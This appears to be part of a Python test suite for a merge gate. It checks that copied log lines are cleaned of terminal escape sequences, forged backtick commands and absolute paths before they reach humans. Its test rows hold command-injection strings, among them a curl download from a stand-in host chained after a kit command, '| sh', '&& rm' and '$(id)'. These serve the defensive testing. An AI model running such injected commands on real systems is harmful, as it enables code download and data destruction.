    for name, raw, _ in CAND_LINES:
        lib = cands / name / ".uak/bin/lib"
        lib.mkdir(parents=True)
        (lib / "line.txt").write_bytes(raw)
        (lib / "smoke-init.sh").write_text('cat "$(dirname "$0")/line.txt"\n', encoding="utf-8", newline="\n")
    shutil.copy(str(r.package / ".uak/bin/lib/untrusted.sh"), str(eng / "lib/untrusted.sh"))
    (eng / "lib/smoke-init.sh").write_text("printf '%%s\\n' '%s'\n" % ENGINE_SUGGEST, encoding="utf-8", newline="\n")
    h = base / "harness.sh"
    h.write_text(FAIL_HARNESS, encoding="utf-8", newline="\n")
    out = r.run([r.bash, h.as_posix()] + [p.as_posix() for p in (r.package / ".uak/bin", repo, logs, outs, fakes, cands, eng)],
                cwd=base, allowed=None)
    expect(out.returncode == 0, "the harness ran: rc %d %s" % (out.returncode, out.stderr[-800:]))
    fails = []

    def check(ok, msg):
        if not ok:
            fails.append(msg)
    fixed = {"refuse": "the last error line is not shown: this machine's awk reads characters, not bytes, so the kit cannot clean it",
             "leak": "the last error line is not shown: the kit's cleaner of untrusted text failed (exit 2)"}
    raw_bits = ("\x1b", "\x07", "owned", "/home/joe", "\u202e", "\u200b", "\u0085", "\ufeff", "`")
    for k in ("real", "refuse", "leak"):
        for n, line in enumerate(lines):
            got = (outs / ("%s-gl-%02d" % (k, n))).read_bytes().decode("utf-8", errors="replace")
            want = ": %s (log: " % (copied(line) if k == "real" else fixed[k])
            check(got.startswith(want) and got.endswith("-unit-%d.log)" % (4000001 + n)) and got.count("(log: ") == 1,
                  "rm_gate_log (%s awk) on %r:\n  got  %r\n  want %r…" % (k, line, got, want))
            if k != "real":
                check(not any(b in got for b in raw_bits) and "\ufffd" not in got,
                      "rm_gate_log (%s awk): no raw text of the line: %r" % (k, got))
        for name, _ in MISSING_LOGS:
            rc, _, reason = (outs / ("%s-miss-%s" % (k, name))).read_bytes().decode("utf-8", errors="replace").partition("\n")
            if name == "none":
                check(rc == "0" and reason == "", "no missing command (%s awk): the gate goes on: %r %r" % (k, rc, reason))
                continue
            check(rc == "1" and reason.startswith("Verify passed while "),
                  "a missing command (%s awk, %s name) still refuses: %r %r" % (k, name, rc, reason))
            check("\x1b" not in reason and "\x07" not in reason and (k == "real" or "owned" not in reason),
                  "a missing command (%s awk, %s name): no raw byte of the name: %r" % (k, name, reason))
            if k == "real":
                check(reason.startswith("Verify passed while %s was missing" % ("rg" if name == "plain" else "x?]0;owned?y")),
                      "a missing command (real awk): the name, cleaned: %r" % reason)
            else:
                check(reason.startswith("Verify passed while a command was missing on this machine (its name is not shown"),
                      "a missing command (%s awk): the fixed text: %r" % (k, reason))
        for name, _, want in CAND_LINES:
            got = (outs / ("%s-sg-%s" % (k, name))).read_bytes().decode("utf-8", errors="replace")
            want_k = want if k == "real" else "bash .uak/bin/uak init-smoke"
            check(got == want_k, "the init-smoke line (%s awk, candidate %s): %r, want %r" % (k, name, got, want_k))
    expect(not fails, "%d checks failed:\n%s" % (len(fails), "\n".join(fails)))
    return "%d log lines, %d Verify logs, %d candidate lines under the machine's awk, a refusing awk (exit 3) and a leaking one (exit 2)" % (
        len(lines), len(MISSING_LOGS), len(CAND_LINES))


MODE_SMOKE = """#!/usr/bin/env bash
case "$(cat '%(mode)s')" in
  pass|verify) exit 0;;
  unverified) printf '%%s\\n' 'PRODUCT_UNVERIFIED: missing .uak/bin/smoke-project; exit 2.';;
esac
cat '%(line)s'
exit 2
"""
MODE_VERIFY = ("if [ \"$(cat '%(mode)s')\" = verify ]; then cat '%(line)s'; exit 1; fi; "
               "test \"$(cat src/value-1.txt)\" = ready-HACK-001")
SMOKE_RED, VERIFY_RED = "Smoke red or product unverified", "Verify / acceptance red"
GENERATED_RED = "Generated file gen/out.txt: its command failed or is missing (bash gen.sh)"


def a_copied_backtick_marks_nothing(r):
    """Through the real gate, each kind of reason that copies a log line: a smoke red that names init-smoke (the kit's
    command), a smoke red of another cause, a Verify red, a generated file whose command fails. Each copied line holds
    backticks (one; a forged pair with the kit's prefix, a harmful tail and an absolute path), a forged "(log: " or
    control bytes. In the terminal, the message to the human and the queue file the only pair is the kit's command (none
    where the kit writes none) and no control byte; the page's noPath and the server's without_paths keep no copied pair
    (a reason with no command of the kit reads exactly as main reads it); the card, as uak dash serves it and through
    without_paths, shows the copied line shortened as main shortens it and the kit's command whole."""
    line_file, mode_file = r.scratch / "uak-261-copied-line.txt", r.scratch / "uak-261-mode.txt"
    line_file.write_text("x\n", encoding="utf-8")
    mode_file.write_text("unverified\n", encoding="utf-8")
    names = {"line": line_file.as_posix(), "mode": mode_file.as_posix()}
    f = smoke_fixture(r, "copied-ticks", MODE_SMOKE % names, MODE_VERIFY % names)
    env = {"PATH": tso.py_shim(r) + os.pathsep + r.env.get("PATH", "")}
    suggest = r.run([r.bash, ".uak/bin/lib/smoke-init.sh", "suggest"], cwd=f.clones[0], env=env).stdout.strip()
    expect("init-smoke --command" in suggest and "--path /" in suggest, "uak start's line has a path to keep: " + suggest)
    f.claim(0, "HACK-001")
    tip = rm.publish(f, 0, "HACK-001")
    hand_in(f, 1000010)
    rm.judge(f)
    rm.approve(f, "HACK-001", tip)
    root = r.package
    setup = load_setup(root)
    rows = (("one backtick", "unverified", COPIED_LINES[0][1], SMOKE_RED, suggest),
            ("a forged (log: note", "unverified", FORGED_NOTE, SMOKE_RED, suggest),
            # Main's smoke-init.sh now suggests a line with "&&" (one the readers would not keep whole, its path cut): the
            # gate gives way to the engine's suggestion.
            ("the gate's command itself, the candidate's line not one plain command", "unverified", "error: `%s`" % suggest,
             SMOKE_RED, suggest),
            ("a smoke red of another cause", "plain", FORGED, SMOKE_RED, None),
            ("a Verify red", "verify", "\x1b[31m" + FORGED + "\x1b]0;owned\x07", VERIFY_RED, None),
            ("a generated file", "pass", FORGED, GENERATED_RED, None))
    fails, seen = [], []

    def check(ok, msg):
        if not ok:
            fails.append(msg)

    def generated(h):
        p = h / ".uak/PROJECT.md"
        p.write_text(p.read_text(encoding="utf-8") + "Generated: gen/out.txt = bash gen.sh\n", encoding="utf-8")
        (h / "gen.sh").write_text("cat '%s'\nexit 1\n" % line_file.as_posix(), encoding="utf-8")
        (h / "gen").mkdir()
        (h / "gen/out.txt").write_text("v1\n", encoding="utf-8")
    with tempfile.TemporaryDirectory(prefix="uak-261-copied-") as t:
        tmp = Path(t)
        for n, (label, mode, line, head, kit) in enumerate(rows):
            expect(len(line.encode("utf-8")) <= 140 and "|" not in line, "%s: a line the gate copies whole" % label)
            if head == GENERATED_RED:
                # main declares gen/out.txt generated by gen.sh; the task changes it (on a branch that took main): the
                # gate runs the command on the merge commit, after a green smoke and Verify.
                push_main(f, "generated", generated, (".uak/PROJECT.md", "gen.sh", "gen/out.txt"))
                wt = f.worktrees[0]
                r.g(wt, "fetch", "-q", "origin")
                r.g(wt, "-c", "user.name=A", "-c", "user.email=a@example.invalid", "merge", "-q", "--no-edit", "origin/main")
                (wt / "gen/out.txt").write_text("v2\n", encoding="utf-8")
                r.g(wt, "add", "gen/out.txt")
                r.g(wt, "-c", "user.name=A", "-c", "user.email=a@example.invalid", "commit", "-q", "-m", "regenerate")
                r.g(wt, "push", "-q", "origin", f.branches[0])
                hand_in(f, 1000050)
                rm.approve(f, "HACK-001", r.g(wt, "rev-parse", "HEAD").stdout.strip(), now=1000051)
            if label.startswith("the gate's command itself"):
                push_main(f, "suggest-and", lambda h: (h / ".uak/bin/lib/smoke-init.sh").write_text(
                    "#!/usr/bin/env bash\nprintf '%s\\n' 'bash .uak/bin/uak init-smoke --command \"npm ci && npm start\" --path /api/queue'\n",
                    encoding="utf-8"), (".uak/bin/lib/smoke-init.sh",))
            line_file.write_bytes((line + "\n").encode("utf-8"))
            mode_file.write_text(mode + "\n", encoding="utf-8")
            out = merge(f, 1000060 + n, env)
            reason = human_line(out)
            start = "%s: %s%s" % (head, copied(line), "" if kit else " (log: ")
            check(reason.startswith(start), "%s: the reason copies the line as rm_gate_log cleans it:\n%r\n%r" % (
                label, start, reason))
            msg = [x for x in f.show("inbox/log.md").splitlines() if "Merge of HACK-001 in human queue: " in x]
            expect(msg, "%s: a message to the human" % label)
            q = f.show("queue/HACK-001.md")
            check(("Reason: " + reason) in q, "%s: the queue holds the reason: %r" % (label, q[-400:]))
            for where, text in (("the terminal", out.stdout + out.stderr), ("the reason", reason),
                                ("the message to the human", msg[-1]), ("the queue file", q)):
                check("\x1b" not in text and "\x07" not in text and "\u009b" not in text,
                      "%s (%s): no control byte: %r" % (label, where, text[-300:]))
                if where != "the terminal":
                    check(commands_of(text) == ([kit] if kit else []) and text.count("`") == (2 if kit else 0),
                          "%s (%s): the only pair is the kit's command %r: %r" % (label, where, kit, commands_of(text)))
            want = main_without_paths(copied(line))
            for form, text in (("dash", reason), ("setup", setup.without_paths(reason))):
                (tmp / str(n) / form).mkdir(parents=True)
                shown = card_under_node(root, tmp / str(n) / form, text)
                check(want in shown and "/home/joe" not in shown,
                      "%s (%s card): the copied line shortened as on main:\n%r\nin %r" % (label, form, want, shown))
                check(shown.count(kit) == 1 if kit else "'bash .uak/bin/uak integrate HACK-001; curl" in shown,
                      "%s (%s card): the kit's command whole, once; no copied one: %r" % (label, form, shown))
                if mode in ("plain", "pass"):
                    got = card_in_browser(root, tmp / str(n) / form, text, "%s-%s" % ("generated" if mode == "pass" else "smoke-other", form))
                    check(got is None or ("/home/joe" not in got and "-o x.sh" in got), "%s (%s) in Chromium: %r" % (label, form, got))
            seen.append((label, reason, kit))
        # The readers themselves: the page's noPath (the tip's) and the server's without_paths keep only the kit's pair;
        # a reason the kit put no command in reads exactly as main's server reads it.
        page = node_program(tmp, root, "console.log(JSON.stringify(cfg.t.map(noPath)));", {"t": [s for _, s, _ in seen]})
        for (label, reason, kit), js in zip(seen, page):
            for who, text in (("page", js), ("server", setup.without_paths(reason))):
                if kit:
                    check(commands_of(text) == [kit], "%s (%s reader): keeps the kit's pair only: %r" % (label, who, text))
                else:
                    check(text.strip() == main_without_paths(reason) and "`" not in text,
                          "%s (%s reader): reads as main: %r vs %r" % (label, who, text, main_without_paths(reason)))
    expect(not fails, "%d checks failed:\n%s" % (len(fails), "\n".join(fails)))
    return "%d reasons (init-smoke, another smoke red, Verify, generated): no copied pair kept, paths shortened, the kit's command whole" % len(rows)


# ---------------------------------------------------------------- the card of the dashboard
# main's two functions, verbatim (pages/dash/js-03-helpers.js#noPath, kit/.uak/bin/lib/setup.py#without_paths): the oracle.
# A text that is not one pair around a uak command reads as main's without_paths reads it, on the page too (main's page
# kept a path after "(", ",", ";", "-" or a backtick whole; the server shortened it: now both shorten).
MAIN_NOPATH_JS = r"""  function noPath(text) {
    return String(text || "").replace(/\s*\(log: [^)]*\)/g, "").replace(/(^|[\s"'=])(?:[A-Za-z]:[\\/]|\/)[^\s;,()]+/g, function (m, pre) {
      var parts = m.slice(pre.length).replace(/[\\/]+$/, "").split(/[\\/]/); return pre + (parts[parts.length - 1] || "…");
    });
  }"""
MAIN_ABSOLUTE_PATH = re.compile(r"(?<![\w.:/\\])(?:[A-Za-z]:[\\/]|/)[^\s;,()]+")
MAIN_LOG_NOTE = re.compile(r"\s*\(log: [^)]*\)")


def main_without_paths(text):
    text = MAIN_LOG_NOTE.sub("", str(text or ""))
    return MAIN_ABSOLUTE_PATH.sub(lambda m: re.split(r"[\\/]", m.group(0).rstrip("/\\"))[-1] or "…", text).strip()


U = "bash .uak/bin/uak "
# Rows both functions must give exactly: the one pair around a uak command kept whole, everything else as main's server.
EDGE_ROWS = (
    ("run `%sx --path /a/b` now /c/d" % U, "run `%sx --path /a/b` now d" % U),
    ("run `%sx --path /a/b and /c/d" % U, "run `%sx --path b and d" % U),             # one backtick: nothing kept
    ("a /x/y `%sc\n--path /p/q` b /m/n" % U, "a y `%sc\n--path q` b n" % U),         # a newline: not one command
    ("run `%sa --path /x/y` then `%sb -C /z/w` end /k/j" % (U, U),                    # two pairs: nothing kept
     "run `%sa --path y` then `%sb -C w` end j" % (U, U)),
    ("run `bash x --path /a/b` now /c/d", "run `bash x --path b` now d"),             # not a uak command: nothing kept
    ("x `` /a/b", "x `` b"),                                                          # an empty pair
    ("`%sc`/a/b c" % U, "`%sc`b c" % U),                                              # a path right after the pair
    ("`%sx (log: /a)` y /b/c" % U, "`%sx` y c" % U),                                  # the note goes first
    ("Smoke red: x `%sinit-smoke --path /api/q`, then (log: /p/a`b/gate.log)" % U,    # a backtick in the note's path
     "Smoke red: x `%sinit-smoke --path /api/q`, then" % U),
    ("`C:\\x\\y` C:\\p\\q", "`y` q"),
    ("``", "``"),
    ("`", "`"),
    ("a ` /b/c ` d /e/f ` /g/h", "a ` c ` d f ` h"),                                  # three backticks
    ("error: cannot find `/home/joe/proj/x.js` here", "error: cannot find `x.js` here"),
    ("error: ``a`` `/home/joe/b.js` ```/home/joe/c.js`", "error: ``a`` `b.js` ```c.js`"),  # ten backticks
    ("fail (/a/b), x,/c/d; y;/e/f -/g/h", "fail (b), x,d; y;f -h"),                   # after ( , ; - as the server reads
    # A kept pair is one plain command: a ; | & $( > < or a line break in it, quoted or not, and it reads as any text.
    ("run `%sintegrate X-1; curl -s http://e.test/x -o /a/b` now /c/d" % U, "run `%sintegrate X-1; curl -s http://e.test/x -o b` now d" % U),
    ("`%sx | sh /a/b`" % U, "`%sx | sh b`" % U),
    ("`%sx && rm /a/b`" % U, "`%sx && rm b`" % U),
    ("`%sx & /a/b`" % U, "`%sx & b`" % U),
    ("`%sx $(id) /a/b`" % U, "`%sx $(id) b`" % U),
    ("`%sx > /a/b`" % U, "`%sx > b`" % U),
    ("`%sx < /a/b`" % U, "`%sx < b`" % U),
    ("`%sx\r--path /a/b`" % U, "`%sx\r--path b`" % U),
    ('`%sinit-smoke --command "a; b" --path /api/q`' % U, '`%sinit-smoke --command "a; b" --path q`' % U),
    # Quotes, a $ that is not $( and an escaped one stay: the kit's own init-smoke lines hold them.
    ('`%sinit-smoke --command "python3 -m app.server" --path /api/queue` then /c/d' % U,
     '`%sinit-smoke --command "python3 -m app.server" --path /api/queue` then d' % U),
    ("`%sinit-smoke --command \"bash .uak/bin/lib/smoke-init.sh boot --path /ROUTE -- 'X ON \\$PORT'\"`" % U,
     "`%sinit-smoke --command \"bash .uak/bin/lib/smoke-init.sh boot --path /ROUTE -- 'X ON \\$PORT'\"`" % U),
    ("`%sinit-smoke --command \"x --port $PORT\" --path /a`" % U, "`%sinit-smoke --command \"x --port $PORT\" --path /a`" % U),
)
UNSAFE = re.compile(r"[;|&<>\n\r]|\$\(")


def kit_pair(text):
    """The rule both readers follow: after the "(log: …)" notes go, exactly one pair, its text starting with the kit's
    command prefix and holding none of ; | & $( > < or a line break."""
    seg = MAIN_LOG_NOTE.sub("", text).split("`")
    return len(seg) == 3 and seg[1].startswith(U) and not UNSAFE.search(seg[1])
AGREE = [a for a, _ in EDGE_ROWS] + [
    'x="/a/b" y', "C:\\Users\\me\\f.txt", "see /a/b/ now", "a\t/x/y", "/root/only", "plain words",
    "Smoke red: x; exit 2. (log: /p/q.log)", "path '/a/b'", "`bash .uak/bin/uak integrate X-1` records it"] + [
    # Each character before a path (ASCII, a tab, letters and digits of other scripts, a combining mark).
    t for c in [chr(n) for n in range(32, 127)] + ["\t", "é", "中", "٣", "²", "\u0301", "ß"]
    for t in ("a" + c + "/x/y z", c + "/x/y", "a " + c + "C:\\x\\y z")]


def own_texts():
    """50 texts with no backtick: ten paths in five places."""
    paths = ("/private/tmp/x y/gate.log", "C:\\Users\\a\\b.txt", "D:/w/x/", "/", "/api/queue", ".uak/bin/uak",
             "../rel/path", "http://h/x/y", "a/b/c", "/x/y,z")
    places = ("{p}", "see {p} now", 'x="{p}"', "fail ({p}) end", "a, {p}; b (log: {p}) tail")
    return [pl.format(p=p) for p in paths for pl in places]


def kit_texts(root):
    """Every reason the gate can write (its RM_REASON lines, with their variables) and every queue Reason of the tests."""
    out = re.findall(r"""RM_REASON=["']([^"'\n]*)""", (root / ".uak/bin/lib/review-merge.sh").read_text(encoding="utf-8"))
    for t in sorted((root / ".uak/tests").glob("test_*.py")):
        out += re.findall(r"Reason: ([^\\\n\"%]+)", t.read_text(encoding="utf-8", errors="replace"))
    return sorted(set(out))


def node_program(tmp, root, body, cfg):
    """Run BODY under node with the tip's noPath, main's as mainNoPath, and CFG; returns what BODY prints as JSON."""
    node = shutil.which("node")
    expect(node, "node runs the page's function (every CI runner has it)")
    dash = (root / ".uak/bin/lib/dash.html").read_text(encoding="utf-8")
    m = re.search(r"\n  function noPath\(text\) \{.*?\n  \}\n", dash, re.S)
    expect(m, "the page has its noPath")
    prog = ("var fs = require('fs'); var cfg = JSON.parse(fs.readFileSync(process.argv[2], 'utf8'));\n" + m.group(0) +
            "var mainNoPath = (function () {\n" + MAIN_NOPATH_JS + "\n  return noPath; })();\n" + body)
    (tmp / "nopath.js").write_text(prog, encoding="utf-8")
    (tmp / "nopath.json").write_text(json.dumps(cfg), encoding="utf-8")
    done = subprocess.run([node, str(tmp / "nopath.js"), str(tmp / "nopath.json")], capture_output=True, text=True,
                          encoding="utf-8", timeout=120)
    expect(done.returncode == 0, done.stderr[:1500])
    return json.loads(done.stdout)


def load_setup(root):
    spec = importlib.util.spec_from_file_location("uak261_setup", str(root / ".uak/bin/lib/setup.py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def queue_data(reason):
    d = truth.rich_data()
    d["queue"] = [{"task": "T-6", "state": "HUMAN", "reason": reason, "at": d["generated"] - 50}]
    return d


def card_in_browser(root, tmp, reason, name):
    """The card in Chromium (a screenshot into UAK_SHOTS when set); its text, or None without a browser."""
    try:
        with layout.browser(root, tmp, queue_data(reason)) as pg:
            card = pg.locator(".need li", has_text="needs a human").first
            text = card.inner_text()
            if SHOTS:
                Path(SHOTS).mkdir(parents=True, exist_ok=True)
                card.screenshot(path=str(Path(SHOTS) / ("card-%s.png" % name)))
                pg.screenshot(path=str(Path(SHOTS) / ("page-%s.png" % name)))
            return text
    except layout.NoBrowser:
        return None


def card_under_node(root, tmp, reason):
    """The card's sentence as the page's own script draws it under node (the stub of test_dashboard_layout)."""
    res = layout.page_load(root, tmp, [{"tab": "sum"}], base=queue_data(reason))
    expect(res is not None, "node draws the page")
    # The stub's tree keeps elements only (" needs a human" is a text node): the card is the list item whose sentence
    # starts as the reason does, and its copy button names the task.
    head = reason.split(":")[0]
    cards = [t for t in layout.walk(res[0]["tree"]) if t["t"] == "li" and
             [k for k in layout.walk(t) if k["t"] == "p" and (k.get("x") or "").startswith(head)]]
    expect(len(cards) == 1, "one card starts %r: %d" % (head, len(cards)))
    expect(any(k["t"] == "b" and layout.text_of(k).startswith("T-6") for k in layout.walk(cards[0])), "the card is T-6's")
    # What a person reads: the paragraph, then the text of the command box under it (when the page draws one).
    para = [k for k in layout.walk(cards[0]) if k["t"] == "p"][0]["x"]
    boxes = [layout.text_of(k) for k in layout.walk(cards[0]) if "way" in layout.classes(k) and "cmd" in layout.classes(k)]
    return " ".join([para] + boxes)


def the_card_shows_the_command_whole(r):
    root = r.package
    setup = load_setup(root)
    browser = []
    with tempfile.TemporaryDirectory(prefix="uak-261-card-") as t:
        tmp = Path(t)
        if not all(k in REASONS for k in ("lost", "none", "smoke")):
            for case in (a_lost_task_base_names_the_way_out, a_missing_smoke_project_names_init_smoke):
                try:
                    case(r)
                except Exception:  # noqa: BLE001  (that case reports its own failure; the reasons it printed are kept)
                    pass
        # The real reasons, as uak dash serves them (written) and as the setup server serves them (without_paths first):
        # the screens first, so a run on an older kit still leaves its "before" pictures.
        served = []
        for key in sorted(REASONS):
            for form, text in (("dash", REASONS[key]), ("setup", setup.without_paths(REASONS[key]))):
                served.append((key, form, text))
                (tmp / key / form).mkdir(parents=True)
                got = card_in_browser(root, tmp / key / form, text, "%s-%s" % (key, form))
                if got is not None:
                    browser.append((key, form, got))
        expect(sorted(REASONS) == ["lost", "none", "smoke"], "the three reasons were printed: %r" % sorted(REASONS))
        want = {"lost": ["bash .uak/bin/uak integrate HACK-001"], "none": ["bash .uak/bin/uak integrate HACK-001"]}
        for key, form, text in served:
            cmds = commands_of(REASONS[key])
            marked = (len(cmds) == 1 and cmds[0].startswith("bash .uak/bin/uak init-smoke --command ")) if key == "smoke" else cmds == want[key]
            expect(marked, "%s: the reason marks its command: %r" % (key, cmds))
            shown = card_under_node(root, tmp / key / form, text)
            for c in cmds:
                expect(c in shown, "%s (%s): the card shows the command byte for byte:\n%r\nin %r" % (key, form, c, shown))
            expect("`" not in shown and "(log:" not in shown and "/private/" not in shown, "%s (%s): %r" % (key, form, shown))
            clean_joins("%s on the card (%s)" % (key, form), shown)
        for key, form, got in browser:
            for c in commands_of(REASONS[key]):
                expect(c in got, "%s (%s) in Chromium: %r not in %r" % (key, form, c, got))
        # The two functions: the rows, the same answer on a table, and main's server's answer wherever a text is not one
        # pair around a uak command.
        texts = sorted(set(own_texts() + kit_texts(root) + AGREE + [line for _, line in RAW_LINES] +
                           [copied(line) for _, line in RAW_LINES]))
        expect(len(own_texts()) == 50 and len(kit_texts(root)) >= 20, "texts: %d of the kit" % len(kit_texts(root)))
        plain = [x for x in texts if not kit_pair(x)]
        out = node_program(tmp, root, "console.log(JSON.stringify({ rows: cfg.rows.map(noPath), agree: cfg.agree.map(noPath),"
                           " tip: cfg.plain.map(noPath), main: cfg.plain.map(mainNoPath) }));",
                           {"rows": [a for a, _ in EDGE_ROWS], "agree": AGREE, "plain": plain})
        for (text, want_row), js in zip(EDGE_ROWS, out["rows"]):
            expect(js == want_row and setup.without_paths(text) == want_row.strip(),
                   "row %r: page %r, server %r, want %r" % (text, js, setup.without_paths(text), want_row))
        for text, js in zip(AGREE, out["agree"]):
            expect(js.strip() == setup.without_paths(text), "the page and the server agree on %r: %r vs %r" % (text, js, setup.without_paths(text)))
        moved = 0
        for text, tip, before in zip(plain, out["tip"], out["main"]):
            expect(tip.strip() == main_without_paths(text), "the page reads %r as main's server: %r vs %r" % (
                text, tip, main_without_paths(text)))
            expect(setup.without_paths(text) == main_without_paths(text), "the server reads %r as on main" % text)
            moved += before.strip() != tip.strip()
    return "%s; %d rows, %d agree, %d texts as main's server (%d read otherwise by main's page); %s" % (
        ", ".join("%s/%s" % (k, f) for k, f, _ in served), len(EDGE_ROWS), len(AGREE), len(plain), moved,
        ("browser, %d cards" % len(browser)) if browser else "no browser: node only")


TESTS = (a_lost_task_base_names_the_way_out, a_missing_smoke_project_names_init_smoke, the_gate_log_copies_no_mark,
         ordinary_text_keeps_mains_bytes, a_failed_cleaner_shows_no_raw_text, a_copied_backtick_marks_nothing,
         the_card_shows_the_command_whole)


# The two longest cases (real gate merges on fixtures of their own) run beside the others, each with a Runner of its own
# (its scratch, HOME and kit home): one after the other, the file took 396 s on Windows (CI run 47505373391, windows (1)),
# over the 300 s a second run needs there. Nothing they share but REASONS, a key each; the card case reads those, so it
# waits for both. Chromium is driven only from the main thread (the card cases), and only the main thread prints.
BESIDE = (a_lost_task_base_names_the_way_out, a_missing_smoke_project_names_init_smoke)


def run_case(test, runner):
    """(the case's PASS or FAIL line, whether it failed)."""
    started = time.monotonic()
    try:
        note = test(runner)
        return "PASS %s (%s, %.2fs)" % (test.__name__, note, time.monotonic() - started), False
    except Exception as exc:  # noqa: BLE001
        return "FAIL %s (%s)" % (test.__name__, str(exc)[:12000]), True


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--package", type=Path, default=Path(__file__).resolve().parents[2])
    parser.add_argument("--case", action="append")
    args = parser.parse_args()
    tso.clean_env()
    failed = []

    def report(result):
        print(result[0], flush=True)
        failed.append(result[1])
    with tempfile.TemporaryDirectory(prefix="uak-gate-way-out-") as tmp:
        package, bash, git = args.package.resolve(), resolve_binary("bash"), resolve_binary("git")
        runner = Runner(package, Path(tmp).resolve(), bash, git)
        chosen = [t for t in TESTS if not args.case or t.__name__ in args.case]
        with concurrent.futures.ThreadPoolExecutor(max_workers=len(BESIDE)) as pool:
            beside = []
            for test in chosen:
                if test in BESIDE:
                    own = Path(tmp) / ("beside-" + test.__name__)
                    own.mkdir()
                    beside.append(pool.submit(run_case, test, Runner(package, own.resolve(), bash, git)))
            for test in chosen:
                if test in BESIDE:
                    continue
                if test is the_card_shows_the_command_whole:
                    for future in beside:
                        report(future.result())
                    beside = []
                report(run_case(test, runner))
            for future in beside:
                report(future.result())
    fails = sum(failed)
    print("GATE_REASONS_WAY_OUT_RESULT %s failed=%d" % ("PASS" if not fails else "FAIL", fails))
    return 1 if fails else 0


if __name__ == "__main__":
    raise SystemExit(main())
